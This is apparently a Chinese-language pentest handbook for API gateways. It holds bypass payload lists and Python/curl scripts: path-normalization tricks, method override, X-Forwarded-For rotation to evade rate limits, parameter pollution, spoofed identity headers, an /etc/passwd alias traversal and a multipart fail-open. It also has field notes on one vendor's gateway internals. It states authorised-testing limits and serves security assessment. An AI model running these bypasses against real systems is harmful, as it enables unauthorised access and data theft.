# API 网关安全测试手册

> 新增内容来自 class01 `api-gateway-test` / class02 `api-sec` / class03 `api-security-testing` / class04 `bypass-toolkit` 等外部库整理；已验证/转述已标注，未逐条实测。401/403 通用八层见 `401-403-bypass.md`，本篇是网关专项。

## 0. 先认网关（30 秒）

> 先认网关类型，再决定打路径、插件、管理面还是源站；不要一上来喷全字典。

| 网关 | 指纹 | 管理面 / 默认口 | 先试 |
|---|---|---|---|
| Kong | `Server: kong`、`X-Kong-*` | 8001（Admin API）`/routes` `/services` `/plugins` `/consumers`；旧版/未配 admin_listen 可能无鉴权 | 路径规范化、`X-Consumer-*`、插件 anonymous、admin 路由表（只读） |
| APISIX | `Server: APISIX`、`X-APISIX-*` | 9180（Admin API）`/apisix/admin/routes` `/services` `/plugins/list`；旧版默认 admin key（公开默认值，现场核对） | admin 路由表（只读）、`X-API-KEY`、route `uri/vars/priority`、插件 |
| Nginx/OpenResty | `Server: nginx` | `merge_slashes`、`proxy_pass` 尾斜杠、`alias`、`internal`、`error_page` | 路径规范化、`X-Accel-Redirect`、alias 穿越、内部跳转 |
| Spring Cloud Gateway | `Server: spring`、actuator | `/actuator/gateway/routes`、`/globalfilters`、`/refresh`；CVE-2022-22947 SpEL（写路由，慎用） | actuator 路由表、Path predicate/StripPrefix/RewritePath、SpEL |
| Envoy/Istio | `Server: envoy`、`x-envoy-*` | admin 9901 `/config_dump` `/clusters` `/stats` | `x-envoy-original-path`、ext_authz 头、H2/H2C |
| Traefik | `Server: traefik` | dashboard 8080 `/api/rawdata` `/dashboard/` | `X-Forwarded-*`、path matcher、dashboard |
| AWS API Gateway | `x-amzn-*`、`execute-api` | 无管理面；resource policy / Lambda authorizer | stage/path、`X-Forwarded-For`、authorizer 错误语义 |
| Azure APIM | `Ocp-Apim-*` | developer portal / management API | subscription key、backend id、`X-Forwarded-*` |
| 自研/方法名路由 | `Server: jfe`、`isFromGateway`、`API不存在` | 错误码 oracle | 方法名/functionId、错误码分层、前缀白名单（见 §十一） |

> 管理面只做**只读枚举/看路由表**；禁止改路由、插件、配置、上游。改配置是生产变更，不是验证。

## 一、路径规范化绕过

### 1.1 原理

```
API 网关和后端服务对路径的规范化处理不一致

网关: /api/admin → 拒绝访问
后端: /api/./admin → 规范化为 /api/admin → 允许访问

结果: 绕过网关的访问控制
```

### 1.2 常见 Payload

```bash
# 点号绕过
/api/./admin
/api/admin/.
/api/./admin/.

# 双斜杠
/api//admin
/api///admin

# URL 编码
/api/%2e/admin
/api/%2e%2e/admin
/api/%2f/admin

# 分号绕过（Spring Boot）
/api/;/admin
/api/admin;/

# 反斜杠（Windows）
/api\admin
/api\\admin

# 混合
/api/.;/admin
/api/;./admin
/api/%2e;/admin
```

### 1.3 测试脚本

```python
import requests

def test_path_normalization(base_url, protected_path):
    """测试路径规范化绕过"""
    
    payloads = [
        f"{protected_path}",
        f"./{protected_path}",
        f"{protected_path}/.",
        f"/{protected_path}",
        f"//{protected_path}",
        f"/{protected_path.replace('/', '%2f')}",
        f"/{protected_path.replace('/', '%2e/')}",
        f";/{protected_path}",
        f"{protected_path};/",
        f"/.;/{protected_path}",
    ]
    
    for payload in payloads:
        url = f"{base_url}{payload}"
        r = requests.get(url)
        
        print(f"[{r.status_code}] {payload}")
        
        if r.status_code == 200:
            print(f"    [!] 可能绕过成功")
            print(f"    响应长度: {len(r.text)}")

# 使用示例
test_path_normalization("https://target.com", "/api/admin")
```

---

## 二、HTTP 方法覆盖

### 2.1 原理

```
某些 API 网关支持通过请求头覆盖 HTTP 方法

GET /api/user/123 → 只读，允许
DELETE /api/user/123 → 删除，拒绝

GET /api/user/123
X-HTTP-Method-Override: DELETE
→ 网关看到 GET，放行
→ 后端看到 DELETE，执行删除
```

### 2.2 常见请求头

```bash
X-HTTP-Method-Override: DELETE
X-Method-Override: DELETE
X-HTTP-Method: DELETE
X-Method: DELETE
_method: DELETE
```

### 2.3 测试脚本

```bash
# 测试方法覆盖
curl -X GET "https://target.com/api/user/123" \
  -H "X-HTTP-Method-Override: DELETE" \
  -H "Authorization: Bearer TOKEN"

curl -X POST "https://target.com/api/user/123" \
  -H "X-Method-Override: PUT" \
  -H "Content-Type: application/json" \
  -d '{"role": "admin"}'
```

---

## 三、API 版本回退

### 3.1 原理

```
旧版本 API 可能缺少安全检查

/v2/api/user → 有权限检查
/v1/api/user → 无权限检查（已废弃但未下线）
```

### 3.2 测试方法

```bash
# 枚举 API 版本
curl "https://target.com/v1/api/user"
curl "https://target.com/v2/api/user"
curl "https://target.com/v3/api/user"
curl "https://target.com/api/v1/user"
curl "https://target.com/api/v2/user"

# 测试旧版本是否有漏洞
# 1. 权限检查缺失
# 2. 输入验证不足
# 3. 已知漏洞未修复
```

### 3.3 自动化脚本

```python
def test_api_versions(base_url, endpoint):
    """测试 API 版本回退"""
    
    versions = ["v1", "v2", "v3", "v4", "v5"]
    patterns = [
        f"/{{}}/{endpoint}",
        f"/{endpoint}/{{}}",
        f"/api/{{}}/{endpoint}",
        f"/api/{endpoint}/{{}}",
    ]
    
    for version in versions:
        for pattern in patterns:
            path = pattern.format(version)
            url = f"{base_url}{path}"
            
            r = requests.get(url)
            
            if r.status_code != 404:
                print(f"[{r.status_code}] {path}")
                
                # 测试是否有权限检查
                r_unauth = requests.get(url)  # 不带 token
                if r_unauth.status_code == 200:
                    print(f"    [!] 无权限检查")
```

### 3.4 版本不在 path：Header / Query / Accept

```bash
# 版本可能在头/查询/媒体类型，不在 path
curl "https://target.com/api/user" -H "X-API-Version: 1"
curl "https://target.com/api/user" -H "Accept-Version: 1.0"
curl "https://target.com/api/user?api-version=1.0"
curl "https://target.com/api/user" -H "Accept: application/vnd.target.v1+json"
```

> 旧版本可能保留旧鉴权/旧字段；同一 path 换版本头，比枚举 `/v1/` 更隐蔽。对照：新版本 401/403、旧版本 200/业务数据，才算差分。

---

## 四、速率限制绕过

### 4.1 X-Forwarded-For 轮换

```python
import requests
import random

def bypass_rate_limit_xff(url, count=100):
    """通过轮换 X-Forwarded-For 绕过速率限制"""
    
    for i in range(count):
        # 生成随机 IP
        fake_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        
        headers = {
            "X-Forwarded-For": fake_ip,
            "X-Real-IP": fake_ip,
            "X-Originating-IP": fake_ip,
        }
        
        r = requests.get(url, headers=headers)
        print(f"[{i+1}] {fake_ip} → {r.status_code}")
        
        if r.status_code == 429:
            print("    速率限制仍然生效")
            break
```

### 4.2 API Key 轮换

```python
def bypass_rate_limit_keys(url, api_keys):
    """通过轮换 API Key 绕过速率限制"""
    
    for i, key in enumerate(api_keys):
        r = requests.get(url, headers={"X-API-Key": key})
        print(f"[{i+1}] Key {key[:10]}... → {r.status_code}")
```

### 4.3 端点变体

```bash
# 相同功能的不同端点可能有独立的速率限制

# 端点 1
curl "https://target.com/api/search?q=test"

# 端点 2（相同功能）
curl "https://target.com/api/v2/search?q=test"
curl "https://target.com/search?q=test"
curl "https://target.com/api/query?keyword=test"
```

### 4.4 先找限流键，再谈绕过

| 限流键 | 验证 |
|---|---|
| IP | 换 `X-Forwarded-For` / `X-Real-IP` / `Forwarded`；看 429 是否跟走 |
| API Key / Consumer | 换 key / 匿名 consumer / 失效 key；看是否独立计数 |
| JWT `sub` / `jti` | 同 key 换不同用户/票据；看是否按用户计数 |
| Route / Path | 同功能不同 path/版本；看是否独立桶 |
| Header / Query 自定义键 | `X-Client-Id` / `tenantId` / `appId` 等；改值看是否换桶 |

> 只做小样本（3-5 次）证明换键有效，不压测、不打满；429 与 403 要分清（限流 vs 封禁）。

---

## 五、API 文档泄露

### 5.1 常见路径

```bash
# Swagger / OpenAPI
/swagger.json
/swagger.yaml
/openapi.json
/openapi.yaml
/api-docs
/api-docs.json
/v2/api-docs
/v3/api-docs
/swagger-ui.html
/swagger-ui/
/api/swagger.json
/api/swagger-ui.html

# GraphQL
/graphql
/graphiql
/graphql/schema
/graphql/console

# RAML
/api.raml
/raml/api.raml

# API Blueprint
/api.apib
/apiary.apib

# WADL
/application.wadl
/api/application.wadl
```

### 5.2 自动化扫描

```bash
# ffuf 批量检测
ffuf -u "https://target.com/FUZZ" \
  -w api-docs-paths.txt \
  -mc 200,301,302 \
  -o api-docs-results.json

# 从 JS 文件中提取 API 文档 URL
grep -rE "(swagger|openapi|api-docs)" *.js
```

### 5.3 利用 API 文档

```python
import requests
import json

def exploit_swagger(swagger_url):
    """从 Swagger 文档中提取所有端点"""
    
    r = requests.get(swagger_url)
    swagger = r.json()
    
    base_path = swagger.get('basePath', '')
    paths = swagger.get('paths', {})
    
    endpoints = []
    
    for path, methods in paths.items():
        for method, details in methods.items():
            endpoint = {
                'path': base_path + path,
                'method': method.upper(),
                'summary': details.get('summary', ''),
                'parameters': details.get('parameters', []),
            }
            endpoints.append(endpoint)
    
    return endpoints

# 使用示例
endpoints = exploit_swagger("https://target.com/swagger.json")

for ep in endpoints:
    print(f"{ep['method']} {ep['path']}")
    print(f"  {ep['summary']}")
    
    # 测试每个端点
    # ...
```

### 5.4 网关管理面 / 路由表

- **Kong**：`GET /routes`、`/services`、`/plugins`、`/consumers`、`/upstreams`；旧版/未配 `admin_listen` 可能无鉴权。只读枚举，不改。
- **APISIX**：`GET /apisix/admin/routes`、`/services`、`/plugins/list`；`X-API-KEY` 旧版默认值现场核对。只读枚举。
- **Spring Cloud Gateway**：`GET /actuator/gateway/routes`、`/globalfilters`；`/actuator/mappings` 看路由。CVE-2022-22947 可 SpEL 写路由，属生产变更，仅在明确授权且可回滚时验证。
- **Envoy admin**：`/config_dump`、`/clusters`、`/stats`；Traefik dashboard `/api/rawdata`；Nginx `stub_status`。
- 路由表里重点看：`strip_path` / `path_handling` / `preserve_host` / `methods` / `hosts` / `headers` / `snis` / `priority` / `RewritePath` / `StripPrefix`；这些决定“网关匹配的路径”和“后端收到的路径”是否一致。

> 管理面只做只读枚举；不要改路由/插件/上游。管理面进不去，不代表网关没洞；回到路径/插件/源站。

---

## 六、批量操作滥用

### 6.1 原理

```
批量 API 可能绕过单条记录的限制

单条: POST /api/user → 速率限制 10次/分钟
批量: POST /api/users/batch → 速率限制 10次/分钟，但每次可处理100条

结果: 实际可处理 1000条/分钟
```

### 6.2 测试方法

```bash
# 查找批量端点
/api/users/batch
/api/users/bulk
/api/users/import
/api/batch
/api/bulk

# 测试批量操作
curl -X POST "https://target.com/api/users/batch" \
  -H "Content-Type: application/json" \
  -d '{
    "users": [
      {"id": 1, "action": "delete"},
      {"id": 2, "action": "delete"},
      ...
      {"id": 1000, "action": "delete"}
    ]
  }'
```

---

## 七、参数污染（HPP）

### 7.1 原理

```
网关和后端对重复参数的处理不一致

请求: /api/user?id=1&id=2

网关: 取第一个 id=1 → 检查权限（自己的 ID）→ 放行
后端: 取最后一个 id=2 → 返回他人数据

结果: 越权访问
```

### 7.2 测试方法

```bash
# 重复参数
curl "https://target.com/api/user?id=MY_ID&id=VICTIM_ID"

# 数组参数
curl "https://target.com/api/user?id[]=MY_ID&id[]=VICTIM_ID"

# JSON 参数污染
curl -X POST "https://target.com/api/user" \
  -H "Content-Type: application/json" \
  -d '{"id": "MY_ID", "id": "VICTIM_ID"}'
```

---

## 八、Kong 特定绕过

### 8.1 路径规范化

```bash
# Kong 对路径的处理
/api/admin → 拒绝
/api/%61dmin → 绕过（URL 解码）
/api/admin%2f → 绕过（尾部斜杠）
```

### 8.2 插件绕过

```bash
# Kong 插件可能有配置错误

# 测试 JWT 插件
curl "https://target.com/api/protected" \
  -H "Authorization: Bearer invalid_token"

# 测试 ACL 插件
curl "https://target.com/api/admin" \
  -H "X-Consumer-Groups: admin"
```

---

## 九、Nginx 特定绕过

### 9.1 merge_slashes

```bash
# Nginx merge_slashes off 时
/api//admin → 不合并斜杠
/api///admin → 可能绕过规则
```

### 9.2 proxy_pass 配置错误

```nginx
# 错误配置
location /api/ {
    proxy_pass http://backend/;
}

# 请求: /api/../admin
# 转发: http://backend/../admin → http://backend/admin
```

### 9.3 alias / internal / error_page

- `location /static { alias /data/; }` → `/static../etc/passwd`；见 `path-traversal-lfi-test.md`「Nginx alias 缺斜杠」。
- `internal` / `X-Accel-Redirect` / `error_page` 可能把用户输入变成内部跳转；只读到 web 根外文件/内部接口才算，只反射 Host 不算。

---

## 十、AWS API Gateway 特定绕过

### 10.1 资源策略绕过

```bash
# 测试 IP 白名单
curl "https://api-id.execute-api.region.amazonaws.com/prod/endpoint" \
  -H "X-Forwarded-For: 允许的IP"
```

### 10.2 Lambda 授权器绕过

```bash
# 测试授权器逻辑
curl "https://api-id.execute-api.region.amazonaws.com/prod/endpoint" \
  -H "Authorization: Bearer malformed_token"

# 观察错误信息，可能泄露授权逻辑
```

---

## 十一、方法名路由型网关（`jnos.*` / `functionId` 型）探测法【class01 来源方实战 · 本库未复测】

> 形态：网关的**路由键不是 URL 路径**，而是形如 `jnos.<域>.<服务>.<方法>`（JD 系）、`functionId=xxx`（传统 JD）、`<appCode>.<service>.<method>`（开放平台）的方法名。`Server: jfe` + 错误体含 `isFromGateway`/`env` 是本形态的强指纹。

### 11.1 识别
1. 请求任意路径 → 得到 `{"msg":"API不存在","code":501,...}` 而非框架 404 → 疑似方法名路由。
2. 从**前端 JS**（文档中心/控制台 chunk）提取 `jnos.*` 形态字符串，用它们作为路径直接请求 → 命中即确认。

### 11.2 错误码即探测地图（先建表再打）
| 错误体 | 含义 | 怎么用 |
|---|---|---|
| `API不存在` 501 | 路由不存在（**含内部路径直连**） | 基线；**内部路径不可直连，别浪费预算** |
| `签名信息不存在` 503 | 路由存在、需开放 API 签名 | 定位开放面 |
| `token失效,请登录！` 504 | 路由存在且需会话 | **反证“某接口免鉴权”的对照包** |
| `API未上线` 505 | 路由已注册但本环境未部署 | **多环境差异线索** |
| `当前网关不支持访问该类型接口` | 开放 API 网关拒绝内部接口 | 说明类型隔离生效 |
| `不支持的请求类型!` 103 | 方法不对（业务层） | 定方法 |
| `系统执行出错` 20001 | **该路径无对应方法 handler** | 与“缺参数”区分，见 11.4 |
| `当前接口的HTTP请求不支持 GET 方法!` 999 | 路由存在、方法不匹配 | 路由存在性确认 |

### 11.3 三条硬规矩
1. **内部路径不可直连**：从错误体 `path` 字段学到的内部路由（`/user/v1/...`、`/fs/readContent`、`/file/v1/ossSignedUrl`、`/account/v1/info`、`/client`）打在**同一网关**上一律 501 —— 网关只认方法名。
2. **方法名参数 ≠ 业务参数**：请求里的 `apiCode` 在本体系是**路由键**（含点号被路由到开放演示路由 `/helloworld`、不含点号落到文档路由），因此它对**任何字符都不设校验**、看似“可注入”，实则永远到不了业务逻辑。**先确认参数角色，再谈注入。**
3. **`functionId` 型分发器常被网关统一收口**：`GET /jnos.middle.msg.msgEntranceV2?body=<urlencode(JSON)>&functionId=<任意>` → 网关固定映射内部 `/client` 并强制 token，`functionId` 取任意值均 504（6 值×194 路由实测）。

### 11.4 方法错配（白名单按“错误方法”登记）的判据
- 现象：某些路径用**非标准方法**（如 POST）能**绕过网关鉴权直达业务层**，但返回 `20001 系统执行出错`。
- **判定有无 handler**：同一路径发 **8 组不同参数**，若响应**完全同构**（响应种类数=1）→ 无 handler（方法错配，不可达）；若出现参数校验类回显（`[xx不能为空]`、`参数验证不通过`）→ **handler 存在且未鉴权**，跟进构造参数。
- 本体系实例：`customer-api` 60 条 / `data-api` 22 条属前者（方法错配不可达）；`shop-api` 的 `GET /api/shop/v1/business_end_home/query_feature` 属后者（`shopId=0` 返回功能开关配置），且同族其余 6 个接口返回 `NotLogin` → **白名单遗漏而非路径族无鉴权**，这是可以出报告的形态。

### 11.5 逃逸尝试的既定失败清单（jfe 网关，来源方实测）
方法覆盖（`X-HTTP-Method-Override`/`X-Method-Override`/`_method`/form `_method`）、16 种路径规范化（末尾 `/`、`/.`、`//`、`;`、`;.js`、`.json`、大小写、`%2f`）、Host 头污染（→403）、内部用户头伪造（`p-pin`/`User-mnp`/`User-mup`/`uuid`/`Jnos-*`）、`x-jnos-token` 伪造（JWT alg=none/base64/明文/空）、`Jnos-App-Code` 6 值交叉 —— **全部无效**。此清单可直接作为同类网关的“不必重复”基线。

## 十二、网关错误码分层 oracle（应用存在 → 代理点存在 → 会话门已过）【2026-09-22 补录】

**认**：网关在同一个 HTTP 200 里用不同错误码区分“未注册 / 未登录 / 缺参数”——先建码表再打。  
**打**：① isportal `/proxy/{app}{uri}` 三阶梯：`APP_CONFIG_NOT_EXIST`（app 未注册）→ `PROXY_NOT_EXIST`（app 在、代理点不在）→ `USER_NOT_LOGIN`（代理点存在、需登录）；② mtop：`SESSION_EXPIRED`（需登录）↔ `BIZPARAM_MISSED`（**已过会话门、只差参数**，属好消息）。  
**算成**：免鉴权枚举出内部应用名与接口白名单（阶梯每上一层 = 一个存在性 oracle）；`BIZPARAM_MISSED` / `MUST_LOGIN` 类补参数即可能出数据。  
**假点**：`SESSION_EXPIRED` 是一票否决，别硬打；阶梯只证明存在性，不算越权（补参后仍撞登录门 = 记设计缺陷）。  
来源：class01 工作区测试记录（2026-09-22）[转述·来源方已验证，本库未复测]

## 十三、白名单粒度：前缀级 vs 精确路径（随机路径对照测法）【2026-09-22 补录】

**认**：网关鉴权白名单按**前缀**配置时，该前缀下任意路径（含不存在的路径）都不过滤器；按**精确路径**配置才安全。  
**打**：同 host 先打一个**随机不存在路径**做对照——返回过滤器放行体（如 `{"code":1,"message":"No message available"}`）= 前缀级白名单（危险）；返回 `token.expired` 类 = 精确匹配（安全）。再对候选前缀逐个复打确认边界。  
**算成**：前缀下可达业务接口（不存在路径也被放行 = 白名单过粗）；配合“同服务里 401 与 200 混排即漏配”的判据定位漏配族。  
**假点**：放行 ≠ 有 handler（`No message available` 正说明无 handler，只证明过滤器放行）；若业务层 fail-closed，如实降级为“网关层绕过”。  
来源：class01 工作区测试记录（2026-09-22）[转述·来源方已验证，本库未复测]

## 十四、解析失败即放行：Content-Type 解析差穿透鉴权【2026-09-22 补录】

**认**：网关在“无法解析请求体”时选择**放行而非拒绝**（解析器异常路径即 fail-open）。  
**打**：① `Content-Type: multipart/form-data` **不带 boundary**；② **重复两个 Content-Type**（顺序敏感：multipart 必须在前，反向无效）。任一形态下用**任意路径 × 任意方法**打受保护接口。  
**算成**：原被拦路径穿透（实例：某物流域，452 路径全通，响应正文逐字节相同 = 确实到后端）。识别法：拿已知受保护路径做基线（`{"error":"NotLogin"}` + CL:20），再用无 boundary 重放，响应层指纹一变即为穿透。  
**变体/假点**：网关按 URI 放行、业务按 body 形态分支（扁平 body 命中匿名回调分支，嵌套 body 反被判需 token）；同机制在 WAF 侧见 `waf-bypass.md` §五（Content-Type / multipart 解析器差异）。  
来源：class01 工作区测试记录（2026-09-22）[转述·来源方已验证，本库未复测]

## 十五、鉴权豁免表按「方法 + 路径」逐条登记（极性可相反）【2026-09-22 补录】

**认**：豁免/白名单表逐条登记，同一系统可并存“GET 豁免 / POST 拦”与“POST 豁免 / GET 拦”两族（极性相反 = 人工登记遗漏的信号）。  
**打**：同路径**穷举方法**（GET/POST/PUT/DELETE/PATCH/OPTIONS/HEAD），看哪条落到业务层；配套查两类盲区：**HTTP 方法域盲区**（PUT/DELETE/PATCH 直穿鉴权过滤器）与**静态后缀白名单**（`.html` / `.js` / `.css` 结尾放行）。  
**算成**：换方法/加后缀后，从“过滤器统一拦”变成**业务层响应**——判据分三态：`414 会话已过期`=过滤器拦 / `405`=穿过过滤器但方法未注册 / `200+业务码`=未认证可执行。  
**假点**：405 只说明穿过过滤器、接口存在，不等于可执行；方法切换的历史清单见 `401-403-bypass.md` §三，本条的增量是“豁免表极性 / 静态后缀 / 方法域”三个维度。  
来源：class01 工作区测试记录（2026-09-22）[转述·来源方已验证，本库未复测]

## 十六、身份头 / 插件 / 路由匹配（网关鉴权的三个盲区）

### 16.1 网关注入的身份头
Kong/APISIX 等在鉴权后向上游注入：
`X-Consumer-Username` / `X-Consumer-Groups` / `X-Credential-Identifier` / `X-Authenticated-User` / `X-User-Id` / `X-Employee-Id` / `X-Forwarded-User`
- 打：客户端主动带同名头，看上游是否信任；对照不带/带假值。
- 算成：上游按这个头识别身份，出他人数据/高权操作。
- 假点：网关会覆盖/剥离这些头；上游不读；只能改展示。
- 交叉：`idor-test.md`「自定义身份头当会话」。

### 16.2 插件匿名 / 跳过
- **Kong**：`config.anonymous` 允许匿名 consumer；`key_claim_name` / `claims_to_verify` / `run_on_preflight` 配置错；ACL `X-Consumer-Groups` 被上游信任。
- **APISIX**：`consumer-restriction` / `jwt-auth` / `key-auth` / `openid-connect` 插件；`X-API-KEY` 空/默认；匿名 consumer。
- **Spring Cloud Gateway**：`Path` predicate 与 `StripPrefix` / `RewritePath` 顺序；actuator routes。
- **Envoy**：ext_authz 的 `x-auth-request-*` 头；上游信任。
- 打：无 token / 空 key / 失效 key / 匿名 consumer / 算法 none；看是否落到业务层。
- 算成：业务数据/写操作；只到业务错误 = 半条。

### 16.3 路由匹配 vs 鉴权顺序
- 路由键：`strip_path`、`path_handling`、`preserve_host`、`methods`、`hosts`、`headers`、`snis`、`priority`；Spring `Path` / `StripPrefix` / `RewritePath`；Envoy `prefix_rewrite` / `regex_rewrite`。
- 打：同 host 换 path 前缀/后缀、Host/SNI、方法、头、query；看“网关匹配的路径”和“后端收到的路径”是否不同。
- 算成：鉴权插件看原路径，后端收到重写后的受保护路径；或路由优先级把请求送到没挂鉴权的路由。
- 假点：改 Host/路径后只是 404/默认页；后端也鉴权。

## 十七、gRPC / WebSocket / H2 网关面

- **gRPC**：`grpcurl -plaintext host:port list` 看 reflection；`te: trailers`、`:path` / `:authority` 与 HTTP/1 路由不一致；gRPC-Web 可能绕过只在 REST 路由上挂的鉴权。
- **WebSocket**：`Upgrade: websocket` 握手常不走普通 REST 鉴权；见 `websocket-test.md`。
- **HTTP/2**：`:path` / `:authority` 与下游 H1 重写差异；H2.CL / H2.TE / H2C；见 `http-smuggling-test.md`。
- 打：同一业务口的 REST / WS / gRPC 三入口都测；不要只测 REST。
- 算成：WS/gRPC 读到他人数据/执行操作；只连上不算。

## 十八、证据 / 假点 / 停止

- **网关绕过本身不是报告标题**；按最终影响写未授权读/越权写/接管/IDOR，并按 `src-value` §2.5/§2.6 判（普通 PII 不单收；IDOR 要 ID 批量/可枚举）。
- 错误码 oracle 只证明“应用/路由存在”，不证明越权；`No message available` = 无 handler；405 = 过了过滤器但方法未注册；`BIZPARAM_MISSED` = 过了会话门、缺参数；`SESSION_EXPIRED` = 登录门。
- 只到网关后、应用仍鉴权 = 半条；继续找只缺参数的接口。
- 2-3 分钟一个网关；全 401/403 → 记录网关/WAF 指纹换资产；通用八层见 `401-403-bypass.md`。
- 禁改管理面路由/插件/上游；禁高并发/DoS；请求走私/SpEL 写路由只在授权、可回滚、低影响下做；禁登出用户会话。

## 十九、测试工具

### Arjun（参数发现）

```bash
# 安装
pip3 install arjun

# 发现隐藏参数
arjun -u https://target.com/api/user

# 可能发现: debug=1, internal=1, admin=true
```

### Kiterunner（API 端点发现）

```bash
# 安装
go install github.com/assetnote/kiterunner@latest

# 扫描 API 端点
kr scan https://target.com -w routes.txt

# 使用 Assetnote 词表
kr scan https://target.com -A=apiroutes-210228
```


## 证据 / 假点 / 红线

| 算成 | 不算 |
|---|---|
| 网关错误码/路由差异 + 应用业务 JSON/写成功 | 只 404/405 差异 |
| 管理面只读信息 | 只 UI 页面 |
| 绕过 WAF/ACL 读到 marker | 只 200 登录页 |

**红线：** 管理面只读；不改路由/配置；不批量/压测；只自己的测试账号；证明即停。
